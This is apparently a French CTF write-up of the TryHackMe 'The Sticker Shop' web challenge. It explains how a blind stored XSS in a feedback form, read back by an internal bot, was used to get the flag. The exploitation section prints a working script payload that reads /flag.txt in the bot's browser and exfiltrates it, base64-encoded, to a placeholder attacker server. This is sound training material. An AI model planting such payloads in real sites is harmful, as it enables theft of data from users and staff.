---
title: "THM The Sticker Shop — XSS stockée aveugle et exfiltration par bot"
date: 2026-12-09 01:00:00 +0100
categories: [CTF, TryHackMe]
tags: [thm, linux, web, xss, blind-xss, exfiltration]
author: k3u5
description: "Challenge web The Sticker Shop : un formulaire de retour est relu par un navigateur automatisé, ce qui permet une XSS stockée aveugle et la récupération d'un fichier protégé par le réseau."
permalink: /posts/thm-the-sticker-shop/
---

## Présentation du challenge

| Information | Détail |
|---|---|
| Plateforme | TryHackMe |
| Challenge | The Sticker Shop |
| Système | Linux (Ubuntu) |
| Catégorie | Web, XSS |
| Difficulté | Facile |
| Objectif | un seul flag |

Ce challenge est un grand classique : le flag est sur le serveur, dans un fichier que nous ne
pouvons pas atteindre directement. Mais **quelqu'un d'autre peut l'atteindre** — un navigateur
automatisé qui relit les messages laissés par les visiteurs.

## 1. Reconnaissance

```text
22/tcp    open  ssh   OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
8080/tcp  open  http  Werkzeug 3.0.1, Python 3.8.10
```

Le service web est sur le port **8080**, pas sur 80. Le titre est « Cat Sticker Shop ».

Une correction utile : les notes initiales supposaient une cible **Windows**. Le scan dit le
contraire — OpenSSH et Werkzeug sur Ubuntu, CPE `linux_kernel`. L'hypothèse d'origine n'a jamais
été corrigée dans les notes de l'époque ; c'est exactement le genre d'erreur silencieuse qui fait
ensuite chercher au mauvais endroit.

## 2. Énumération

La boutique présente des stickers et une page `/feedback`. Celle-ci contient un formulaire
`POST /submit_feedback` avec un unique champ `feedback`.

Il n'y a ni compte, ni vhost, ni interface d'administration. La surface se limite à ce
formulaire — ce qui est déjà un indice : **la seule fonctionnalité qui accepte une entrée
utilisateur est la seule à pouvoir être vulnérable**.

L'objectif est identifié dans la description du challenge : `/flag.txt`, à la racine du site. Une
tentative d'accès direct échoue — le fichier n'est pas servi aux visiteurs, seulement consultable
par un navigateur interne.

## 3. La vulnérabilité

**XSS stockée aveugle**. Le contenu soumis dans le formulaire de retour est conservé puis
**affiché dans le navigateur d'un opérateur** (un « bot » de support client / assurance qualité).

« Aveugle » signifie que nous ne voyons jamais la page où le payload s'exécute : nous n'obtenons
aucun retour direct. Il faut donc faire parler la cible vers nous.

Deux points rendent l'exploitation possible :

1. le contenu n'est pas échappé avant restitution ;
2. le navigateur du bot est **sur la même origine** que `/flag.txt`, donc une requête émise depuis
   la page peut lire le fichier.

## 4. Exploitation

La stratégie est simple : lire le fichier depuis le navigateur du bot, puis l'envoyer vers un
serveur que nous contrôlons.

```html
<script>
fetch("/flag.txt", { credentials: "same-origin" })
  .then(r => r.text())
  .then(t => { fetch("http://<notre-serveur>:8891/" + btoa(t)); });
</script>
```

Le payload est soumis dans le champ `feedback`. On démarre une écoute HTTP sur le port 8891, et
on attend que le bot relise le message.

```text
loot/exfil.log  ->  21 requêtes reçues, une seule valeur base64 distincte
```

Le volume est un détail intéressant : le bot a relu le message de nombreuses fois (ré-exécutions),
produisant du bruit. Ce qui compte n'est pas le nombre de rappels mais **le nombre de valeurs
distinctes** : une seule ici, donc un seul résultat stable. Décoder le base64 donne le flag.

## 5. Élévation de privilèges

Sans objet : le challenge est web, à flag unique, et aucun shell n'est obtenu.

## 6. Difficultés et fausses pistes

- **L'instance a changé d'adresse en cours de session** (une seconde IP a été fournie). Une partie
  des tests directs sur `/flag.txt` échouait donc pour une raison purement réseau, sans rapport
  avec la sécurité de l'application.
- **L'hypothèse « Windows » était fausse** et n'a pas été corrigée dans les notes. Un scan le
  disait explicitement.
- Le script d'écoute HTTP n'a pas été conservé : c'est une lacune de traçabilité, même si le
  journal de réception constitue une preuve suffisante.

## 7. Récupération de l'objectif

| Objectif | Emplacement | Statut |
|---|---|---|
| flag unique | `/flag.txt` (lu par le navigateur du bot) | obtenu |

Valeur masquée : `[FLAG MASQUÉE]`.

## 8. Ce que j'ai appris

1. **Une XSS aveugle se prouve par un canal sortant.** Sans infrastructure de réception, elle est
   indétectable.
2. **La même origine suffit** : le navigateur du bot donne accès à ce que nous ne pouvons pas
   atteindre, parce qu'il est « à l'intérieur » du périmètre de confiance.
3. **Distinguer le nombre de rappels du nombre de résultats** : un bot qui repasse vingt fois ne
   donne pas vingt réponses.
4. **Corriger ses notes quand un scan contredit une hypothèse** : la cible était Linux, pas
   Windows.

## 9. Références

- OWASP — Cross Site Scripting, catégorie « stored » et « blind »
- Same-origin policy et portée de `fetch` avec `credentials: same-origin`

---

*Rédigé par k3u5 — recherche en cybersécurité et write-ups CTF.*
